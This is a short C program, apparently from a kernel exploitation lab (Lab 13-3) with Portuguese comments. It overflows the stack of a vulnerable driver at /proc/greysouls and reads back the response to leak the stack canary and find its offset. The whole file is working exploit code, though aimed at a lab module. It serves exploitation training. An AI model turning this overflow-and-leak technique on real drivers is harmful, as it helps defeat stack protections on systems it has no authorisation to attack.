/*
 * leak.c — Lab 13-3.
 *
 * Abre /proc/greysouls, envia um payload para disparar o overflow e depois
 * lê os bytes que o driver devolve (a PACKET inteira), para procurar o
 * canário e localizar o offset em que ele aparece na resposta.
 *
 * Compilação:
 *   gcc leak.c -o leak -m64 -static -O0
 */
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#define PACKET 0x1000
#define STACK_SIZE 0x1000

int main(void)
{
	int fd, i;
	unsigned char payload[STACK_SIZE];
	unsigned long leaked[PACKET / 8];

	memset(payload, 'A', sizeof(payload));
	fd = open("/proc/greysouls", O_RDWR);
	if (fd < 0) {
		perror("open");
		return 1;
	}
	/* Overflow: o módulo copia para a stack sem checar o limite. */
	if (write(fd, payload, sizeof(payload)) < 0) {
		perror("write");
	}
	if (read(fd, leaked, sizeof(leaked)) < 0) {
		perror("read");
	}
	/* Imprime os primeiros valores vazados; o canário termina em 0x00. */
	for (i = 0; i < 8; i++)
		printf("leak[%d] = 0x%016lx\n", i, leaked[i]);
	close(fd);
	return 0;
}